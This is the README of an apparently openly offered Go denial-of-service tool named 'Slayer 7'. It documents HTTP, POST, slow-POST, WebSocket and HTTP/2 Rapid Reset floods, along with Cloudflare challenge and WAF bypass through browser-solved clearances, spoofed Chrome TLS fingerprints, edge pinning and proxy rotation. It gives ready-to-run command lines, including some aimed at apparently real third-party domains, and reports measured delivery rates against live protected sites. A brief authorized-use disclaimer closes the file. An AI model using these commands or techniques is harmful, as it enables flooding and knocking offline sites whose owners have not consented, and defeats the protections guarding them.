
# ⚔️ Slayer 7 - Application Layer Attack Suite

> A high-performance, multi-method HTTP/S stress testing tool written in **Go**.
Supports both HTTP and HTTPS, multiple attack vectors, proxy rotation, and massive concurrent worker pools.

---
> HTTP/2 Rapid-Reset Exploit 1M+ RPS
![Animation](https://github.com/user-attachments/assets/f33cb033-dfb6-4101-bdb5-507f2e5ad83e)

##  Methods

| Method       | Description                                                  |
| ------------ | ------------------------------------------------------------ |
| `httpget`    | Standard HTTP GET flood                                      |
| `httppost`   | HTTP POST with randomized form / JSON payloads               |
| `rudy`       | Slow POST — large `Content-Length`, drips bytes              |
| `apiflood`   | JSON API flood with randomized endpoints and nested payloads |
| `rapidreset` | HTTP/2 Rapid Reset (CVE-2023-44487), hybrid `-rr` mode       |
| `wsflood`    | WebSocket connection flood with mixed traffic                |
| `cfbypass`   | Cloudflare Turnstile/WAF bypass — solves the challenge once per route via a real Chrome, then floods *through* the shield to origin |
| `cfnaked`    | Same shield-clearing flood with **no solver**: replays a `cf_clearance` you paste in, or runs cookieless. Alias: `cfnosolver` |

**Which method for which site?** → **[METHODS.md](METHODS.md)** — decision path,
recipes per web stack, per-method wire behaviour, knob sizing, counter reading,
and the mismatch table.

Quick pick:

| Target looks like | Use |
|---|---|
| plain page, direct origin | `httpget` |
| login / form endpoint | `httppost` |
| JSON API | `apiflood` |
| WebSocket path (`wss://host/ws`) | `wsflood` |
| HTTP/2 origin, no CDN | `rapidreset` |
| Cloudflare challenge / Turnstile | `cfbypass` (solver) or `cfnaked -cfckfile` |
| CDN-fronted, no challenge | `cfnaked` |

##  Installation

### Prerequisites

* **Go 1.21+**

### Quick Setup

```bash
git clone https://github.com/Syn2Much/Slayer-L7.git
cd Slayer-L7
go mod tidy
go build -o slayer .
```
---

##  Usage

```bash
slayer -t <url> [-m method] [-w workers] [-d duration] [-p proxyfile] [-v] [-r ms]
```

### Flags

| Flag | Default      | Description                             |
| ---- | ------------ | --------------------------------------- |
| `-t` | *(required)* | Target URL (e.g. `https://example.com`) |
| `-m` | `httpget`    | Attack method                           |
| `-w` | `2048`       | Number of concurrent workers            |
| `-d` | `30`         | Duration (seconds)                      |
| `-p` | *(none)*     | Proxy file path (omit for direct mode)  |
| `-v` | `false`      | Print request errors to stderr          |
| `-r` | `0`          | Delay in ms between requests per worker (0 = unlimited) |
| `-x` | `true`       | rapidreset: h2 extras — PING/SETTINGS/WINDOW bursts on every connection (`-x=false` to disable) |
| `-cb`| `true`       | rapidreset: random cache-buster query per stream (`-cb=false` to disable) |
| `-rr`| `100`        | rapidreset: % of connections dedicated to instant reset; the rest carry full requests (`-rr 40`, `0` = pure h2 flood) |
| `-solver` | `http://127.0.0.1:9898` | cfbypass: cf-solver base URL |
| `-sk`| *(none)*     | cfbypass: Turnstile sitekey — adds a `cf-turnstile-response` to POST bodies |
| `-cw`| `32`         | cfbypass: how many proxy routes to pre-solve at startup |
| `-cfconn` | `8`      | cfbypass: max connections per route (1 = pinned ~4 req/s; 12–24 = high volume) |
| `-cfpost` | `0`      | cfbypass: % of requests sent as heavy POST (WAF inspects them and can drop delivery — keep 0) |
| `-cftls` | `auto`      | cfbypass: TLS fingerprint version — `auto` matches the solver UA, or pin e.g. `133` / `154` |
| `-cfck` | *(none)*    | cfnaked: `cf_clearance` cookie string (or a full `Cookie:` header) copied from your browser |
| `-cfckfile` | *(none)* | cfnaked: clearance file — `cookie=` / `ua=` lines, or `proxy\|cookie\|ua` per route |
| `-cfua` | *(none)*    | cfnaked: User-Agent of the browser the clearance came from (default Chrome/154 on Linux) |
| `-cfcheck` | `true`  | cfbypass/cfnaked: test every proxy route first and drop the dead ones (`-cfcheck=false` to skip) |
| `-cfcheckconc` | `256` | cfbypass/cfnaked: parallel proxy checks during pre-flight |
| `-cfcheckto` | `5000` | cfbypass/cfnaked: per-proxy check timeout, ms |
| `-cfh2` | `auto` | cfbypass/cfnaked: wire protocol — `auto` (HTTP/2 when cookieless, HTTP/1.1 with a clearance), `on`, `off` |

---


---
### Dependencies

```
github.com/gorilla/websocket
golang.org/x/net/http2
golang.org/x/net/http2/hpack
```

##  Examples

```bash
# Basic GET flood (60s)
./slayer -t https://target.com -m httpget -d 60

# POST flood via proxies (4096 workers)
./slayer -t https://target.com -m httppost -w 4096 -d 120 -p proxies.txt

# RUDY slow POST
./slayer -t https://target.com -m rudy -w 500 -d 300

# HTTP/2 Rapid Reset via proxies
./slayer -t https://target.com -m rapidreset -w 1024 -p proxies.txt

# Hybrid: 40% of connections reset instantly, 60% carry full requests that the
# edge must forward to the origin — use this against CDN-fronted targets
# (Cloudflare absorbs pure resets at the edge and never forwards them)
./slayer -t https://target.com -m rapidreset -w 2048 -d 60 -p proxies.txt -rr 40

# WebSocket flood
./slayer -t https://target.com -m wsflood -w 2048 -d 60

# API JSON flood
./slayer -t https://target.com -m apiflood -w 2048 -d 90

# Rate-limited GET flood (max ~100 RPS across 10 workers)
./slayer -t https://target.com -m httpget -w 10 -d 60 -r 100

# Verbose mode — print errors to stderr while running
./slayer -t https://target.com -m httpget -d 30 -v

# Cloudflare Turnstile/WAF bypass through the shield to origin
./slayer -t https://console-ptero.raznar.id/ -m cfbypass -w 8 -d 60 \
  -solver http://127.0.0.1:9898 -cfconn 2
```

---

##  cfbypass — Cloudflare shield bypass

Point it at a target that sits behind a Cloudflare managed challenge /
Turnstile, give it a running [cf-solver](https://github.com/FmcStore/cf-solver)
instance, and it clears the shield once per route then keeps flooding *through*
it — so the requests reach origin instead of dying at the edge.

```bash
./slayer -t https://target.behind.cf/ -m cfbypass -w 8 -d 600 \
  -p proxies.txt -solver http://127.0.0.1:9898
```

How it works:

1. **Per-route solving.** `cf_clearance` is bound to the exit IP, so every
   unique proxy route is solved separately: the solver drives a real Chrome
   *through that same proxy*, and the returned User-Agent + cookies are reused
   verbatim on every request made through it. Solutions are cached and
   refreshed every 18 minutes; `-cw` pre-solves a batch at startup.
2. **Chrome fingerprint, matched to the UA.** Cloudflare validates the TLS
   ClientHello against the clearance; stock Go transport and curl are rejected
   even with a valid cookie. The flood replays a real Chrome ClientHello via
   `tls-client`, forced to HTTP/1.1 (mismatched HTTP/2 fingerprints are refused).
   `-cftls auto` (default) reads the version out of the solver's User-Agent and
   picks the matching profile, so the JA4 never disagrees with the UA. It also
   sends Chrome's `sec-ch-ua` hints, `sec-fetch-*`, and header order.
3. **Edge pinning.** A zone resolves to several Cloudflare anycast IPs, and a
   solved clearance is only honoured by *one* of them (measured: one edge 15/15,
   the other 0/15). Go round-robins between them by default, which is why
   delivery used to flap. On first use each route probes the zone's IPs and pins
   its dialer to the edge that accepts the session.
4. **Real paths.** The target page is fetched once through the solved session and
   its same-origin links are harvested; 45% of requests go to those real paths
   with a matching `Referer`, the rest hit the root cache-busted.
5. **GET-only by default.** Cloudflare's WAF inspects large POST bodies and
   invalidates the session, so GET is the default (`-cfpost` opts into POSTs).

Measured against a live managed challenge (`403` + `cf-mitigated: challenge`):

| config | delivered | rate |
|---|---|---|
| plain `httpget` (baseline) | 0 / 1560 | 136 rps |
| `cfbypass -cfconn 8  -w 16` | 6,499 / 6,535 (99.5%) | 327 rps |
| `cfbypass -cfconn 16 -w 32` | 13,041 / 13,180 (98.9%) | 659 rps |
| `cfbypass -cfconn 24 -w 48` | 13,687 / 13,847 (98.9%) | 692 rps |

Against a CF-proxied target with no active challenge (`zelapi.eu.cc`):
**316 of 316 (100%)**. Beyond ~700 rps on a single exit IP Cloudflare starts
escalating the challenge for that IP — that is why routes are rotated.

---

##  cfnaked — the same flood, no solver

Every fingerprint and delivery trick above, with nothing running on port 9898.
Two modes:

**1. Cookieless.** No clearance, no cookies. Works on any zone that proxies
through Cloudflare without an active challenge (WAF-only / bot-scoring sites) —
that is most of them.

```bash
./slayer -t https://target.cf/ -m cfnaked -w 32 -d 600 -cfconn 16
```

**2. Clearance replay.** Open the target in a real browser, pass the challenge
once, then copy the `cf_clearance` cookie (and the UA from that same browser)
into the tool. It reuses the session at flood speed — no browser, no solver.

```bash
./slayer -t https://target.cf/ -m cfnaked -w 32 -d 600 -cfconn 16 \
  -cfck 'cf_clearance=abc...; __cf_bm=xyz...' \
  -cfua 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36'
```

Via file, including one clearance per proxy route (clearance is IP-bound, so with
`-p` you want one line per route):

```
# global (no -p, or a zone that doesn't bind)
cookie=cf_clearance=abc...; __cf_bm=xyz...
ua=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36

# per route:  proxy|cookie|ua
http://user:pass@1.2.3.4:8080|cf_clearance=aaa...; __cf_bm=bbb...|Mozilla/5.0 (...)
direct|cf_clearance=ccc...; __cf_bm=ddd...|Mozilla/5.0 (...)
```

```bash
./slayer -t https://target.cf/ -m cfnaked -w 256 -d 3600 -p proxies.txt \
  -cfconn 12 -cfckfile clearance.txt
```

**3. Protocol.** `-cfh2 auto` (default) picks the wire on its own: HTTP/1.1
whenever a clearance is in play, HTTP/2 stream multiplexing when it isn't. That
split is measured, not guessed — Cloudflare validates `cf_clearance` against the
HTTP/2 frame fingerprint, and tls-client doesn't reproduce Chrome's frame
sequence, so replaying a clearance over h2 is a 100% reject (7,535 sent, 7,535
blocked) while the same cookie over h1.1 delivered 316/426. Cookieless h2
multiplexes streams on one TCP connection: **666 rps from a single IP** against
28 rps for the same IP over 24 h1.1 connections.

The catch: that extra volume is answered with `429` once the IP passes roughly
35–40 rps at origin, so `CF-BLOCKED` climbs while `DELIVERED` stays flat. h2
raises the number of requests you can *issue* per IP, not the number an IP can
*sustainably deliver*. Scale with live routes, not with streams.

Force the protocol with `-cfh2 on` / `-cfh2 off`.

Differences from `cfbypass`:

| | `cfbypass` | `cfnaked` |
|---|---|---|
| needs cf-solver | yes | **no** |
| obtains clearance | automatically, per route | you paste it (or none) |
| cookie handling | hand-set `Cookie` header | per-route cookie jar (`__cf_bm`/`_cfuvid` rotate) |
| everything else | same Chrome TLS/headers, edge pinning, path harvest, GET-first |

Measured on a live managed challenge with a browser-copied clearance:
**5,581 / 5,750 delivered (97.1%) at 479 rps**, and **293 / 293 (100%)** on a
zone with no active challenge. Cookieless against a zone with an active
challenge is 0% by definition — the `CF-BLOCKED` row in the summary tells you
which one you are looking at.

---

##  Proxy File Format

One proxy per line.
Supports HTTP / HTTPS / SOCKS5 with optional authentication.

```
http://proxy1.example.com:8080
http://user:pass@proxy2.example.com:3128
https://proxy4.example.com:8443
socks4://proxy5.example.com:4145
socks5://proxy3.example.com:1080
socks5://user:pass@proxy6.example.com:1080
```

All four schemes are supported on every method, including `rapidreset`
(HTTP CONNECT for http/https, native SOCKS4/4a and SOCKS5 for the others).
Dead proxies are parked on a 45s cooldown and proven-live ones are preferred,
so a mostly-dead pool no longer caps the run.
---
> **⚠️ Disclaimer**
> This tool is intended **only** for authorized security testing and research.
> Use **only** against systems you own or have **explicit written permission** to test.
> Unauthorized use is illegal.
 
## 👤 Author

**Syn2Much**

[![X](https://img.shields.io/badge/@synacket-black?style=flat-square&logo=x)](https://x.com/synacket)
